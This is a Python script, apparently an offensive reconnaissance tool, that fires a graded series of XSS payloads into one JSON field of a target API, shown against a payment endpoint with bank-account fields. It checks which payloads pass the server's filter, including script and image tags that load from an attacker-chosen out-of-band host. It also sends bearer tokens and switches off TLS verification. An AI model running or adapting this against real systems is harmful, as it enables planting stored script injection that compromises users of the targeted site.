#!/usr/bin/env python3
"""Content-filter ladder probe for a single JSON field.

Usage:
  python3 filter_ladder.py --url https://target/api/user/addPayment \
      --template '{"type":"bank","real_name":"Zhang","bank_name":"ICBC","bank_account":"<PAYLOAD>","is_default":1}' \
      --token TOKEN --success-re '"code":200' --oob-host 1.2.3.4:8443

Prints one line per rung: PASS/FAIL + server message. Read the matrix, do not guess.
"""
import argparse, re
import requests, urllib3

urllib3.disable_warnings()

def rungs(host):
    return [
        ("len8", "A" * 8),
        ("len32", "A" * 32),
        ("len50", "A" * 50),
        ("bold", "<b>"),
        ("script_bare", "<script>"),
        ("script_attr", "<script src=x>"),
        ("script_proto", f"<script src=//{host}/s>"),
        ("script_https", f"<script src=https://{host}/s>"),
        ("script_close", f"<script src=//{host}/s></script>"),
        ("img_onerror", "<img src=x onerror=a>"),
        ("img_https", f'<img src="https://{host}/a">'),
        ("svg_onload", "<svg/onload=1>"),
    ]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--template", required=True, help='JSON body with the literal <PAYLOAD> placeholder')
    ap.add_argument("--token", default="", help="Bearer token")
    ap.add_argument("--header", action="append", default=[], help="extra header k=v")
    ap.add_argument("--success-re", default='"code":200')
    ap.add_argument("--oob-host", required=True, help="listener host used inside payloads")
    ap.add_argument("--method", default="POST")
    ap.add_argument("--timeout", type=float, default=20)
    a = ap.parse_args()

    headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    if a.token:
        headers["Authorization"] = "Bearer " + a.token
    for h in a.header:
        k, _, v = h.partition("=")
        headers[k.strip()] = v.strip()

    writer = requests.post if a.method.upper() == "POST" else requests.get
    for name, payload in rungs(a.oob_host):
        body = a.template.replace("<PAYLOAD>", payload)
        try:
            r = writer(a.url, data=body.encode(), headers=headers, timeout=a.timeout, verify=False)
            ok = bool(re.search(a.success_re, r.text))
            print(f"{name:14} {'PASS' if ok else 'FAIL':4} {r.status_code} {r.text[:110]!r}")
        except Exception as e:
            print(f"{name:14} ERR  {type(e).__name__}: {e}")

if __name__ == "__main__":
    main()
